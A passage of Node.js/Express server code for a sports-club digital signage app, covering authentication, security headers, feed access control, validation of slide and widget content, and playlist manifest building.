'use strict';
const crypto = require('node:crypto');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { Transform } = require('node:stream');
const { pipeline } = require('node:stream/promises');
const express = require('express');

const { Store, newId } = require('./store');
const { Hub } = require('./hub');
const { DEFAULT_PORTAL, renderSplash, themeCss } = require('./portal-page');
const { readPortalFiles, writePortalSettings, portalFile } = require('./portal');
const { mountBackupRoutes } = require('./backup-routes');
const { mountRemoteAccessRoutes } = require('./remote-access-routes');
const { mountPowerRoutes } = require('./power-routes');
const { mountUserRoutes } = require('./user-routes');
const { mountBingo } = require('./bingo');
const um = require('./user-model');
const setup = require('./setup');
const { AuditLogger } = require('./audit-log');

const { osUpdateView } = require('./os-update');
const { createHealth } = require('./health');
const { Feeds, LEAGUE_KEY_RE, SHOW_OPTIONS } = require('./feeds');
const fulltime = require('./fulltime');
const auth = require('./auth');
const v = require('./validate');
const pkg = require('../package.json');
const i18n = require('../public/shared/i18n.js');

const PUBLIC_DIR = path.join(__dirname, '..', 'public');

/** Uploadable media: MIME type -> [asset type, file extension]. */
const MEDIA_TYPES = {
  'image/jpeg': ['image', '.jpg'],
  'image/png': ['image', '.png'],
  'image/gif': ['image', '.gif'],
  'image/webp': ['image', '.webp'],
  'image/avif': ['image', '.avif'],
  'image/svg+xml': ['image', '.svg'],
  'video/mp4': ['video', '.mp4'],
  'video/webm': ['video', '.webm'],
  'video/quicktime': ['video', '.mov'],
  'audio/mpeg': ['audio', '.mp3'],
};

const ASSET_TYPES = ['image', 'video', 'url', 'notice', 'menu', 'fixtures', 'scores', 'league', 'widget', 'sponsor'];
const TEXT_TYPES = ['url', 'notice', 'menu', 'fixtures', 'scores', 'league', 'widget', 'sponsor'];
const WIDGET_KINDS = ['clock', 'worldclock', 'weather', 'joke', 'phrase', 'trivia', 'quiz', 'history', 'emoji', 'geoquiz', 'country', 'spotball',
  'transport', 'bankholiday', 'floods', 'carbon', 'quakes', 'currency', 'potd', 'births', 'sky', 'headlines', 'events'];
const CURRENCIES = ['AUD', 'BGN', 'BRL', 'CAD', 'CHF', 'CNY', 'CZK', 'DKK', 'EUR', 'GBP', 'HKD', 'HUF', 'IDR', 'ILS', 'INR', 'ISK', 'JPY', 'KRW', 'MXN', 'MYR', 'NOK', 'NZD', 'PHP', 'PLN', 'RON', 'SEK', 'SGD', 'THB', 'TRY', 'USD', 'ZAR'];
const TOPICS = ['sport', 'film-tv', 'music', 'geography', 'culture', 'mixed'];
const WIDGET_DURATION = { clock: 15, worldclock: 15, weather: 15, joke: 14, phrase: 10, trivia: 12, quiz: 20, history: 18, emoji: 16, geoquiz: 16, country: 14, spotball: 20,
  transport: 20, bankholiday: 12, floods: 12, carbon: 14, quakes: 14, currency: 12, potd: 15, births: 15, sky: 12, headlines: 18, events: 18 };
const DATETIME_RE = /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}$/;
const GRID = { cols: 10, rows: 8 };
const DEFAULT_DURATION = { image: 10, video: 0, url: 30, notice: 12, menu: 20, fixtures: 15, scores: 15, league: 25, widget: 15, sponsor: 20 };
const NOTICE_STYLES = ['default', 'accent', 'amber', 'alert', 'light'];
const ROTATIONS = [0, 90, 180, 270];
const MAX_SCREENS = 200;
const ONLINE_MS = 2.5 * 60 * 1000;

function lanUrls(port, scheme = 'http') {
  const bare = scheme === 'https' ? 443 : 80;
  const urls = [];
  for (const addrs of Object.values(os.networkInterfaces())) {
    for (const a of addrs || []) {
      if (a.family === 'IPv4' && !a.internal) urls.push(`${scheme}://${a.address}${port === bare ? '' : `:${port}`}/`);
    }
  }
  return urls;
}

function createApp(opts = {}) {
  const dataDir = path.resolve(opts.dataDir || process.env.DATA_DIR || path.join(__dirname, '..', 'data'));
  const mediaDir = path.join(dataDir, 'media');
  fs.mkdirSync(mediaDir, { recursive: true });
  const maxUploadBytes = Number(opts.maxUploadMb ?? process.env.MAX_UPLOAD_MB ?? 1024) * 1024 * 1024;
  const port = Number(opts.port ?? process.env.PORT ?? 8080);

  const store = new Store(path.join(dataDir, 'db.json'));
  const hub = new Hub();
  // Phones playing Bingo (lib/play.js) have a stream of their own, so a full
  // room cannot keep a club screen from reconnecting. Up to 500 players, a
  // few per address for a reconnect overlapping the stream it replaces.
  const playHub = new Hub({ maxClients: 600, maxPerScreen: 600, maxPerIp: 4 });
  const limiter = new auth.LoginLimiter();
  const audit = new AuditLogger({ logDir: path.join(dataDir, 'audit') });
  audit.init();
  store.on('change', (revision) => hub.broadcast('changed', { revision }));

  // signage-server engine (sports + widgets), configured from dashboard settings.
  const feeds = new Feeds({
    fetchImpl: opts.feedsFetch || opts.sportsFetch,
    log: opts.log || console.error,
    publicUrl: `${(lanUrls(port)[0] || `http://localhost:${port}/`).replace(/\/$/, '')}/feeds`,
    // One club's wall at /feeds/clubhouse, from a file in the data directory —
    // /var/lib/pitchtribe/clubhouse.json on a card. Absent on a playlist player,
    // which is most of them, and then nothing about this card changes.
    clubFile: opts.clubFile ?? process.env.PITCHTRIBE_CLUB_FILE ?? path.join(dataDir, 'clubhouse.json'),
  });
  const configureFeeds = () =>
    feeds.configure({
      sports: store.data.settings.sports,
      widgets: store.data.settings.widgets,
      title: store.data.settings.clubName || 'PitchTribe',
    });
  configureFeeds();
  // New scores: screens refetch their manifest (live-score slides carry the data).
  // New scores / weather: screens refetch their manifest (those slides carry the data).
  feeds.on('update', (source) => hub.broadcast('changed', { revision: store.data.revision, feeds: source }));

  const app = express();
  app.disable('x-powered-by');
  if (process.env.TRUST_PROXY) app.set('trust proxy', process.env.TRUST_PROXY);

  // HTTPS, when server.js managed to start it. `active` is read on every
  // request, not captured: binding port 443 can fail after the app is built.
  const tlsInfo = opts.tls || null;
  const tlsView = () => {
    if (!tlsInfo || tlsInfo.active === false) return { available: false, redirect: false };
    const suffix = tlsInfo.port === 443 ? '' : `:${tlsInfo.port}`;
    return {
      available: true,
      port: tlsInfo.port,
      url: `https://${tlsInfo.names?.[0] || os.hostname()}${suffix}/admin/`,
      urls: lanUrls(tlsInfo.port, 'https'),
      names: tlsInfo.names || [],
      fingerprint: tlsInfo.fingerprint,
      notAfter: tlsInfo.notAfter,
      redirect: Boolean(data().settings.httpsRedirect),
    };
  };

  // Settings → Secure connection. Only dashboard page loads are sent to HTTPS:
  // the kiosk on this Pi and the screens elsewhere in the club would stop at a
  // certificate warning with no keyboard to dismiss it, and `/healthz`, the
  // player and the feeds carry nothing secret. `?nossl` is the way back in if
  // the warning turns out to be unworkable on someone's phone.
  app.use((req, res, next) => {
    if (req.secure || req.method !== 'GET' || !req.path.startsWith('/admin')) return next();
    const t = tlsView();
    if (!t.redirect) return next();
    if (!String(req.get('accept') || '').includes('text/html')) return next();
    if (req.query.nossl !== undefined) return next();
    const name = String(req.get('host') || '').replace(/:\d+$/, '');
    if (!name || name === 'localhost' || name === '127.0.0.1') return next();
    // 302, not 301: turning the setting off has to be enough, without every
    // phone in the club remembering a permanent redirect.
    return res.redirect(302, `https://${name}${t.port === 443 ? '' : `:${t.port}`}${req.originalUrl}`);
  });

  // ---------- Security headers ----------
  app.use((req, res, next) => {
    res.set({
      'X-Content-Type-Options': 'nosniff',
      'Referrer-Policy': 'same-origin',
    });
    if (req.path.startsWith('/player')) {
      // Screens may embed arbitrary web pages (the "Web page" content type).
      res.set(
        'Content-Security-Policy',
        "default-src 'self'; img-src 'self' data: https:; media-src 'self'; frame-src 'self' http: https:; object-src 'none'; base-uri 'none'"
      );
    } else if (req.path.startsWith('/feeds')) {
      // The engine's display page uses inline styles/script and remote team logos.
      res.set(
        'Content-Security-Policy',
        "default-src 'self'; img-src 'self' https: data:; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline'; connect-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'"
      );
    } else if (!req.path.startsWith('/media/') && !req.path.startsWith('/league/')) {
      res.set({
        'Content-Security-Policy':
          "default-src 'self'; img-src 'self' data: blob:; media-src 'self' blob:; frame-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'; form-action 'self'",
        'X-Frame-Options': 'SAMEORIGIN',
      });
    }
    next();
  });

  // ---------- Signage-server engine at /feeds (sports now, widgets too) ----------
  // The sports display page, scores JSON and SSE are open on the LAN like the
  // player: that is what a club points a second screen at, and it is all public
  // football.
  //
  // Everything that makes the Pi fetch something needs the sports API token or
  // a dashboard login — the POST routes (refresh, push, MCP), and the widget
  // and place-search routes. A Pi can reach things the caller cannot (the club
  // router's admin page, a till, a camera recorder), so an open "fetch this for
  // me" route turns it into a way in. The engine refuses these too; this is the
  // gate that matters, because the embedded engine runs with no token of its own.
  const FEEDS_PRIVATE = /^\/api\/(widgets\/|geocode$|geocode\/)/;
  app.use('/feeds', (req, res) => {
    const readOnly = req.method === 'GET' || req.method === 'HEAD';
    const needsAuth = req.method !== 'OPTIONS' && (!readOnly || FEEDS_PRIVATE.test(req.path));
    if (needsAuth) {
      const token = store.data.settings.sports?.apiToken || '';
      const given = String(req.get('authorization') || '').replace(/^Bearer\s+/i, '');
      const tokenOk =
        token && given.length === token.length && crypto.timingSafeEqual(Buffer.from(given), Buffer.from(token));
      const signed = session(req);
      if (signed?.user && (signed.user.mustChangePassword || !um.can(signed.user, 'settings'))) {
        return res.status(403).json({ error: 'Feed administration requires an owner with a completed password change' });
      }
      const sessionOk = signed && req.get('x-pitchtribe') === '1';
      if (!tokenOk && !sessionOk) {
        res.set('WWW-Authenticate', 'Bearer').status(401).json({ error: 'Unauthorized' });
        return;
      }
    }
    feeds.handle(req, res);
  });

  app.use(express.json({ limit: '1mb' }));

  // ---------- Helpers ----------
  const data = () => store.data;
  const findOr404 = (list, id, what) => {
    const item = list.find((x) => x.id === id);
    if (!item) throw new v.HttpError(404, `${what} not found`);
    return item;
  };
  const route = (fn) => (req, res, next) => {
    try {
      const out = fn(req, res);
      if (out && typeof out.then === 'function') out.catch(next);
    } catch (err) {
      next(err);
    }
  };

  /* Who the session cookie says is asking, or null when nobody is signed in.
     A session either names a volunteer on the people list or is the one the
     club's shared password issues, which is nobody in particular. A named
     session is good only while that account is still there, still switched on,
     and has not been signed out since the cookie was issued, so suspending
     somebody or resetting their password takes their dashboard away on their
     very next request (um.sessionValid). */
  function session(req) {
    const token = auth.parseCookies(req.headers.cookie)[auth.COOKIE];
    const claim = auth.readToken(token, data().settings.sessionSecret);
    if (!claim) return null;
    if (claim.userId) {
      const user = um.findById(data().users, claim.userId);
      return user && um.sessionValid(user, claim.issuedAt) ? { user } : null;
    }
    // Only while the club still has a shared password to have known.
    return data().settings.adminHash ? { user: null } : null;
  }

  const isAuthed = (req) => session(req) !== null;

  /** The signed-in volunteer, or null for a shared-password session. */
  const sessionUser = (req) => {
    const s = session(req);
    return s ? s.user : null;
  };

  /** Dashboard API guard. Mutations also need a custom header, which a
      cross-site form or <img> can't send (CSRF defence alongside SameSite). */
  function requireAuth(req, res, next) {
    if (!isAuthed(req)) return res.status(401).json({ error: 'Please sign in' });
    if (req.method !== 'GET' && req.method !== 'HEAD' && req.get('x-pitchtribe') !== '1') {
      return res.status(403).json({ error: 'Missing request header' });
    }
    const user = sessionUser(req);
    const pathname = req.path.replace(/\/$/, '').toLowerCase();
    const selfPassword = pathname === '/settings/password' && req.method === 'POST';
    const identity = pathname === '/api/auth/me' && ['GET', 'HEAD'].includes(req.method);
    if (user?.mustChangePassword && !selfPassword && !identity) {
      return res.status(403).json({ error: 'Change your password before continuing', code: 'PASSWORD_CHANGE_REQUIRED' });
    }
    if (user && !identity && !selfPassword) {
      const sensitive = /^\/(settings|tls|backup|remote-access|portal|setup)(\/|$)/.test(pathname);
      const mutation = !['GET', 'HEAD', 'OPTIONS'].includes(req.method);
      const content = /^\/(assets|playlists|screens|bingo)(\/|$)/.test(pathname);
      const capability = sensitive ? 'settings' : mutation ? (content ? 'content' : 'settings') : 'view';
      if (!um.can(user, capability)) return res.status(403).json({ error: 'Your role cannot perform this operation' });
    }
    next();
  }

  const publicSettings = () => {
    const s = data().settings;
    return { clubName: s.clubName, defaultPlaylistId: s.defaultPlaylistId, language: s.language || 'en' };
  };

  function sportsView(includeSecrets = true) {
    const s = data().settings.sports;
    return {
      enabled: s.enabled,
      leagues: s.leagues,
      timezone: s.timezone,
      apiToken: includeSecrets ? s.apiToken : undefined,
      running: feeds.sportsOn,
      catalog: feeds.catalog.map(({ key, name }) => ({ key, name })),
      status: feeds.status(),
    };
  }

  function widgetsView() {
    const w = data().settings.widgets;
    return { weather: w.weather, wikipedia: w.wikipedia, trains: w.trains || null, bods: w.bods || null, kinds: feeds.widgetKinds };
  }

  /** One rule for "is this screen with us?", shared by the dashboard and /healthz. */
  const isOnline = (s) => hub.isConnected(s.id) || Date.now() - (s.lastSeen || 0) < ONLINE_MS;

  const screenView = (s) => ({ ...s, online: isOnline(s) });

  // ---------- Content model ----------
  function sanitizeAsset(type, body, existing = {}) {
    const a = {
      name: v.str(body.name ?? existing.name, { max: 120, required: true, field: 'Name' }),
      duration: v.int(body.duration ?? existing.duration, {
        min: type === 'video' ? 0 : 1,
        max: 86400,
        fallback:
          type === 'widget'
            ? WIDGET_DURATION[(body.content && body.content.kind) || (existing.content && existing.content.kind)] || 15
            : DEFAULT_DURATION[type],
      }),
    };
    if (type === 'image' || type === 'video') {
      a.fit = v.oneOf(body.fit ?? existing.fit, type === 'image' ? ['contain', 'cover', 'blur', 'color'] : ['contain', 'cover'], 'contain');
      if (type === 'image') {
        const color = body.backgroundColor ?? existing.backgroundColor ?? '#162943';
        if (!/^#[0-9a-fA-F]{6}$/.test(color)) throw v.bad('Background colour must be a six-digit hex colour');
        a.backgroundColor = color;
      }
    }
    if (type === 'video') a.muted = v.bool(body.muted, existing.muted ?? true);
    if (type === 'url') a.url = v.httpUrl(body.url ?? existing.url);

    const c = { ...(existing.content || {}), ...(body.content || {}) };
    if (type === 'notice') {
      a.content = {
        title: v.str(c.title, { max: 200, field: 'Title' }),
        body: v.str(c.body, { max: 3000, field: 'Message' }),
        style: v.oneOf(c.style, NOTICE_STYLES, 'default'),
      };
      if (!a.content.title && !a.content.body) throw v.bad('A notice needs a title or a message');
    }
    if (type === 'menu') {
      if (c.mode === 'bar') {
        const HEX6 = /^#[0-9a-fA-F]{6}$/;
        const raw = Array.isArray(c.drinks) ? c.drinks.slice(0, 50) : [];
        a.content = {
          mode: 'bar',
          title: v.str(c.title, { max: 200, field: 'Title' }),
          drinks: raw
            .map((d) => {
              const logoAssetId = d?.logoAssetId || null;
              const logoAsset = logoAssetId ? data().assets.find((a) => a.id === logoAssetId && a.type === 'image') : null;
              const logoUrl = !logoAsset && typeof d?.logoUrl === 'string' ? d.logoUrl.trim().slice(0, 2048) : '';
              return {
                name: v.str(d?.name, { max: 100, field: 'Drink name' }),
                color: HEX6.test(d?.color || '') ? d.color : '#888888',
                price: v.str(d?.price, { max: 20, field: 'Price' }),
                memberPrice: v.str(d?.memberPrice, { max: 20, field: 'Member price' }),
                ...(logoAsset ? { logoAssetId: logoAsset.id } : {}),
                ...(logoUrl ? { logoUrl } : {}),
              };
            })
            .filter((d) => d.name),
        };
      } else {
        a.content = {
          title: v.str(c.title, { max: 200, field: 'Title' }),
          text: v.str(c.text, { max: 20000, field: 'Menu' }),
        };
      }
    }
    if (type === 'fixtures') {
      a.content = {
        title: v.str(c.title, { max: 200, field: 'Title' }),
        text: v.str(c.text, { max: 50000, field: 'Fixtures' }),
        limit: v.int(c.limit, { min: 1, max: 20, fallback: 8 }),
      };
    }
    if (type === 'league') a.content = sanitizeLeague(c);
    if (type === 'widget') a.content = sanitizeWidget(c);
    if (type === 'scores') {
      const leagues = Array.isArray(c.leagues) ? c.leagues.filter((k) => typeof k === 'string' && LEAGUE_KEY_RE.test(k)) : [];
      a.content = {
        title: v.str(c.title, { max: 200, field: 'Title' }),
        leagues: [...new Set(leagues)].slice(0, 30),
        show: v.oneOf(c.show, SHOW_OPTIONS, 'all'),
        // Room for a full weekend across several leagues: the slide scrolls what
        // it cannot fit, so the cap is about the size of the feed, not the screen.
        limit: v.int(c.limit, { min: 1, max: 100, fallback: 10 }),
      };
    }
    if (type === 'sponsor') {
      const SPONSOR_TIERS = ['gold', 'silver', 'bronze', 'partner'];
      const raw = Array.isArray(c.sponsors) ? c.sponsors.slice(0, 50) : [];
      a.content = {
        title: v.str(c.title, { max: 200, field: 'Title' }),
        layout: v.oneOf(c.layout, ['grid', 'row'], 'grid'),
        sponsors: raw
          .map((s) => {
            const logoAssetId = s?.logoAssetId || null;
            const logoAsset = logoAssetId ? data().assets.find((x) => x.id === logoAssetId && x.type === 'image') : null;
            const logoUrl = !logoAsset && typeof s?.logoUrl === 'string' ? s.logoUrl.trim().slice(0, 2048) : '';
            return {
              name: v.str(s?.name, { max: 100, field: 'Sponsor name' }),
              tagline: v.str(s?.tagline, { max: 200, field: 'Tagline' }),
              tier: v.oneOf(s?.tier, SPONSOR_TIERS, null) || '',
              ...(logoAsset ? { logoAssetId: logoAsset.id } : {}),
              ...(logoUrl ? { logoUrl } : {}),
            };
          })
          .filter((s) => s.name),

      };
    }
    return a;
  }

  /**
   * A league slide: one to three Full-Time panels (table, fixtures, results)
   * side by side. Each panel holds the code snippet the club generated in
   * Full-Time; parsing it here is what turns a bad paste into a 400 the
   * volunteer can read, instead of a blank screen in the bar.
   */
  function sanitizeLeague(c) {
    const raw = Array.isArray(c.panels) ? c.panels.slice(0, fulltime.MAX_PANELS) : [];
    const panels = raw
      .filter((p) => p && v.str(p.snippet, { max: fulltime.MAX_SNIPPET, field: 'Code snippet' }))
      .map((p, i) => {
        const label = v.str(p.label, { max: 60, field: 'Panel heading' });
        const snippet = v.str(p.snippet, { max: fulltime.MAX_SNIPPET, field: 'Code snippet' });
        fulltime.parseSnippet(snippet, { field: `Panel ${i + 1} ("${label || 'untitled'}")` });
        return { label, snippet };
      });
    if (!panels.length) throw v.bad('Paste at least one Full-Time code snippet (table, fixtures or results)');
    return {
      title: v.str(c.title, { max: 200, field: 'Title' }),
      panels,
      // 0 = fit the panel, which is what a club wants on a TV. A fixed zoom is
      // there for the odd snippet whose own height makes the fit too small.
      zoom: v.int(c.zoom === '' || c.zoom == null ? 0 : Math.round(Number(c.zoom) * 100), { min: 0, max: 600, fallback: 0 }) / 100,
      credit: v.str(c.credit, { max: 200, field: 'Credit' }) || 'Data from The FA Full-Time',
    };
  }

  function num(value, min, max, fallback) {
    const n = Number(value);
    if (value === '' || value == null || !Number.isFinite(n)) return fallback;
    return Math.round(Math.min(max, Math.max(min, n)) * 100) / 100;
  }

  function sanitizeWidget(c) {
    const kind = v.oneOf(c.kind, WIDGET_KINDS, null);
    if (!kind) throw v.bad('Choose a widget');
    const w = { kind, title: v.str(c.title, { max: 200, field: 'Title' }) };
    if (kind === 'clock') {
      w.mode = v.oneOf(c.mode, ['digital', 'analog', 'countdown'], 'digital');
      w.showDate = v.bool(c.showDate, true);
      w.target = DATETIME_RE.test(c.target || '') ? c.target : '';
      w.label = v.str(c.label, { max: 120, field: 'Countdown label' });
      if (w.mode === 'countdown' && !w.target) throw v.bad('Set the date and time to count down to');
    }
    if (kind === 'weather') w.days = v.int(c.days, { min: 0, max: 6, fallback: 3 });
    if (kind === 'quiz' || kind === 'trivia') w.topic = v.oneOf(c.topic, TOPICS, 'sport');
    if (kind === 'quiz') w.source = v.oneOf(c.source, ['bundled', 'opentdb'], 'bundled');
    if (kind === 'transport') {
      const sections = (Array.isArray(c.sections) ? c.sections : []).filter((x) => ['tracker', 'trains', 'buses', 'lines', 'roads', 'planes'].includes(x));
      if (!sections.length) throw v.bad('Choose at least one thing to show');
      w.sections = [...new Set(sections)];
      w.station = /^[A-Za-z]{3}$/.test(c.station || '') ? c.station.toUpperCase() : '';
      if (w.sections.includes('trains') && !w.station) throw v.bad('Enter the 3-letter station code (e.g. BIW for Biggleswade)');
      w.busStop = /^[A-Za-z0-9]{4,20}$/.test(c.busStop || '') ? c.busStop : '';
      if (w.sections.includes('buses') && !w.busStop) throw v.bad('Enter the TfL bus stop ID');
      w.busStopName = v.str(c.busStopName, { max: 60, field: 'Stop name' });
      w.modes = (Array.isArray(c.modes) ? c.modes : ['tube', 'elizabeth-line', 'overground', 'dlr']).filter((m) => ['tube', 'overground', 'dlr', 'elizabeth-line'].includes(m));
      w.planesRadius = v.int(c.planesRadius, { min: 2, max: 100, fallback: 15 });
      w.trackLines = [...new Set((Array.isArray(c.trackLines) ? c.trackLines : String(c.trackLines || '').split(/[\s,]+/))
        .map((l) => String(l).trim().toUpperCase()).filter((l) => /^[A-Z0-9]{1,8}$/.test(l)))].slice(0, 6);
      if (w.sections.includes('tracker') && !w.trackLines.length) throw v.bad('Enter the bus route numbers to track');
      w.trackOperator = /^[A-Za-z0-9]{2,8}$/.test(c.trackOperator || '') ? c.trackOperator.toUpperCase() : '';
      w.trackRadius = v.int(c.trackRadius, { min: 2, max: 60, fallback: 20 });
      w.trackTitle = v.str(c.trackTitle, { max: 80, field: 'Tracker heading' });
    }
    if (kind === 'bankholiday') {
      w.division = v.oneOf(c.division, ['england-and-wales', 'scotland', 'northern-ireland'], 'england-and-wales');
      w.limit = v.int(c.limit, { min: 1, max: 8, fallback: 4 });
    }
    if (kind === 'floods') w.radius = v.int(c.radius, { min: 1, max: 100, fallback: 15 });
    if (kind === 'carbon') {
      const pc = String(c.postcode || '').toUpperCase().replace(/\s+/g, '');
      if (pc && !/^[A-Z]{1,2}\d[A-Z\d]?$/.test(pc)) throw v.bad('Use the first half of a postcode, e.g. SG18');
      w.postcode = pc;
    }
    if (kind === 'quakes') {
      w.feed = v.oneOf(c.feed, ['significant_week', '4.5_week', '4.5_day', '2.5_day'], '4.5_week');
      w.limit = v.int(c.limit, { min: 1, max: 10, fallback: 6 });
    }
    if (kind === 'currency') {
      w.base = v.oneOf(c.base, CURRENCIES, 'GBP');
      w.symbols = [...new Set((Array.isArray(c.symbols) ? c.symbols : ['EUR', 'USD']).filter((x) => CURRENCIES.includes(x) && x !== w.base))].slice(0, 8);
      if (!w.symbols.length) throw v.bad('Choose at least one currency');
    }
    if (kind === 'births') w.limit = v.int(c.limit, { min: 1, max: 10, fallback: 5 });
    if (kind === 'headlines' || kind === 'events') {
      w.url = v.httpUrl(String(c.url || '').trim().replace(/^webcal:\/\//i, 'https://'));
      w.limit = v.int(c.limit, { min: 1, max: 10, fallback: 6 });
      if (kind === 'events') w.days = v.int(c.days, { min: 1, max: 365, fallback: 60 });
    }
    if (kind === 'emoji') w.category = v.oneOf(c.category, ['all', 'Film', 'TV', 'Song'], 'all');
    if (kind === 'geoquiz') w.mode = v.oneOf(c.mode, ['flags', 'capitals', 'mixed'], 'mixed');
    if (kind === 'worldclock') {
      const zones = (Array.isArray(c.zones) ? c.zones : []).slice(0, 8).map((z) => {
        const tz = v.str(z && z.tz, { max: 60, field: 'Time zone' });
        try {
          new Intl.DateTimeFormat('en-GB', { timeZone: tz });
        } catch {
          throw v.bad(`Unknown time zone: ${tz}`);
        }
        return { label: v.str(z.label, { max: 40, required: true, field: 'City name' }), tz };
      });
      if (!zones.length) throw v.bad('Choose at least one city');
      w.zones = zones;
    }
    if (['joke', 'phrase', 'trivia', 'quiz', 'emoji'].includes(kind)) {
      w.extra = v.str(c.extra, { max: 20000, field: 'Your own lines' });
      w.only = v.bool(c.only, false);
      if (w.only && !w.extra) throw v.bad('Add some lines of your own, or untick “Only show mine”');
    }
    if (kind === 'history') {
      w.scope = v.oneOf(c.scope, ['day', 'week', 'month'], 'day');
      w.topic = v.oneOf(c.topic, ['sport', 'entertainment', 'all'], 'sport');
      w.general = v.bool(c.general, false);
      w.limit = v.int(c.limit, { min: 1, max: 12, fallback: 5 });
    }
    if (kind === 'spotball') {
      const img = data().assets.find((x) => x.id === c.imageId);
      if (!img || img.type !== 'image') throw v.bad('Choose a photo for the game');
      w.imageId = img.id;
      w.x = num(c.x, 0, 100, null);
      w.y = num(c.y, 0, 100, null);
      if (w.x === null || w.y === null) throw v.bad('Tap the photo to mark where the ball is');
      w.radius = num(c.radius, 2, 20, 6);
      w.cover = v.bool(c.cover, true);
      w.grid = v.bool(c.grid, true);
      w.revealAt = DATETIME_RE.test(c.revealAt || '') ? c.revealAt : '';
      w.prize = v.str(c.prize, { max: 200, field: 'Prize' });
    }
    return w;
  }

  const gridCell = (x, y) =>
    `${'ABCDEFGHIJKLMNOPQRSTUVWXYZ'[Math.min(GRID.cols - 1, Math.floor((x / 100) * GRID.cols))]}${Math.min(GRID.rows - 1, Math.floor((y / 100) * GRID.rows)) + 1}`;

  /** Spot the ball: the answer only leaves the server once it's revealed. */
  function spotballData(asset, assets) {
    const c = asset.content;
    const img = assets.get(c.imageId);
    if (!img || img.type !== 'image') return { error: 'The photo for this game has been deleted.' };
    const revealed = Boolean(c.revealAt) && Date.now() >= new Date(c.revealAt).getTime();
    let patch = null;
    if (c.cover) {
      // Blur a patch that contains the ball without being centred on it.
      const h = crypto.createHash('sha256').update(asset.id).digest();
      const off = (b) => ((b / 255) - 0.5) * 0.8 * c.radius;
      const clamp = (n) => Math.min(100, Math.max(0, Math.round(n * 100) / 100));
      patch = { x: clamp(c.x + off(h[0])), y: clamp(c.y + off(h[1])), r: Math.round(c.radius * 1.6 * 100) / 100 };
    }
    return {
      src: mediaUrl(img),
      grid: c.grid ? GRID : null,
      patch,
      prize: c.prize,
      revealAt: c.revealAt,
      revealed,
      answer: revealed ? { x: c.x, y: c.y, cell: gridCell(c.x, c.y) } : null,
    };
  }

  /** Live data inlined into a slide (scores, widgets). */
  function slideData(asset, assets) {
    if (asset.type === 'scores') return feeds.events(asset.content);
    if (asset.type !== 'widget') return undefined;
    const c = asset.content;
    if (c.kind === 'spotball') return spotballData(asset, assets);
    if (c.kind === 'clock' || c.kind === 'worldclock') return undefined;
    const { kind, title, ...opts } = c; // every widget option goes to the engine
    return feeds.widget(kind, opts);
  }

  function sanitizePlaylist(body, existing) {
    const assets = new Map(data().assets.map((a) => [a.id, a]));
    const items = Array.isArray(body.items) ? body.items : existing.items;
    if (items.length > 500) throw v.bad('Too many items in one playlist');
    return {
      name: v.str(body.name ?? existing.name, { max: 80, required: true, field: 'Playlist name' }),
      showClock: v.bool(body.showClock, existing.showClock ?? true),
      ticker: v.str(body.ticker ?? existing.ticker, { max: 2000, field: 'Ticker' }),
      items: items
        .filter((it) => it && assets.has(it.assetId) && assets.get(it.assetId).type !== 'audio')
        .map((it) => ({
          id: typeof it.id === 'string' && /^[\w-]{1,32}$/.test(it.id) ? it.id : newId(),
          assetId: it.assetId,
          enabled: v.bool(it.enabled, true),
          duration: it.duration === null || it.duration === '' || it.duration === undefined ? null : v.int(it.duration, { min: 0, max: 86400 }),
          schedule: v.schedule(it.schedule),
        })),
    };
  }

  function sanitizeMusicList(body, existing = {}) {
    const audioIds = new Set(data().assets.filter((asset) => asset.type === 'audio' && asset.file).map((asset) => asset.id));
    const tracks = body.tracks === undefined ? (existing.tracks || []) : body.tracks;
    if (!Array.isArray(tracks) || tracks.length > 500) throw v.bad('Music list must have at most 500 tracks');
    if (tracks.some((id) => !audioIds.has(id))) throw v.bad('Music list contains an unavailable MP3 track');
    return {
      name: v.str(body.name ?? existing.name, { max: 80, required: true, field: 'Music list name' }),
      tracks: tracks.slice(),
      shuffle: v.bool(body.shuffle, existing.shuffle || false),
      repeat: v.oneOf(body.repeat ?? existing.repeat, ['all', 'one', 'off'], 'all'),
    };
  }

  function mediaUrl(asset) {
    return asset.file ? `/media/${asset.file.filename}` : undefined;
  }

  function resolveContent(content, assets) {
    if (!content) return content;
    if (content.mode === 'bar') {
      return {
        ...content,
        drinks: (content.drinks || []).map((d) => {
          if (!d.logoAssetId) return d;
          const a = assets.get(d.logoAssetId);
          const src = a ? mediaUrl(a) : undefined;
          return src ? { ...d, logoSrc: src } : d;
        }),
      };
    }
    if (Array.isArray(content.sponsors)) {
      return {
        ...content,
        sponsors: content.sponsors.map((s) => {
          if (!s.logoAssetId) return s;
          const a = assets.get(s.logoAssetId);
          const src = a ? mediaUrl(a) : undefined;
          return src ? { ...s, logoSrc: src } : s;
        }),
      };
    }
    return content;
  }

  function buildManifest(playlist, screen) {
    const d = data();
    const assets = new Map(d.assets.map((a) => [a.id, a]));
    const items = [];
    for (const it of playlist ? playlist.items : []) {
      const a = assets.get(it.assetId);
      if (!a || !it.enabled) continue;
      items.push({
        id: it.id,
        assetId: a.id,
        type: a.type,
        name: a.name,
        duration: it.duration ?? a.duration,
        schedule: it.schedule,
        src: mediaUrl(a),
        url: a.url,
        fit: a.fit,
        backgroundColor: a.backgroundColor,
        muted: a.muted,
        content: resolveContent(a.content, assets),
        data: slideData(a, assets),
        updatedAt: a.updatedAt,
      });
    }
    const musicList = d.musicLists.find((list) => list.id === (screen ? screen.musicListId : d.musicLists[0]?.id));
    const music = musicList ? {
      id: musicList.id, name: musicList.name, shuffle: musicList.shuffle, repeat: musicList.repeat,
      tracks: musicList.tracks.map((id) => assets.get(id)).filter((asset) => asset?.type === 'audio' && mediaUrl(asset))
        .map((asset) => ({ id: asset.id, name: asset.name, src: mediaUrl(asset) })),
      enabled: screen ? screen.musicEnabled !== false : true,
      volume: screen ? (screen.musicVolume ?? 70) : 70,
      schedule: screen?.musicSchedule || {},
    } : null;
    return {
      revision: d.revision,
      music,
      generatedAt: new Date().toISOString(),
      clubName: d.settings.clubName || 'PitchTribe',
      language: (screen && screen.language) || d.settings.language || 'en',
      screen: screen ? { id: screen.id, name: screen.name, rotation: screen.rotation || 0 } : null,
      // A live mode that replaces the playlist until cleared. It is in the
      // manifest (not only pushed) so a screen that reboots or misses a push
      // still comes back in the right mode, with the game so far.
      takeover: screen?.takeover?.mode ? {
        mode: screen.takeover.mode,
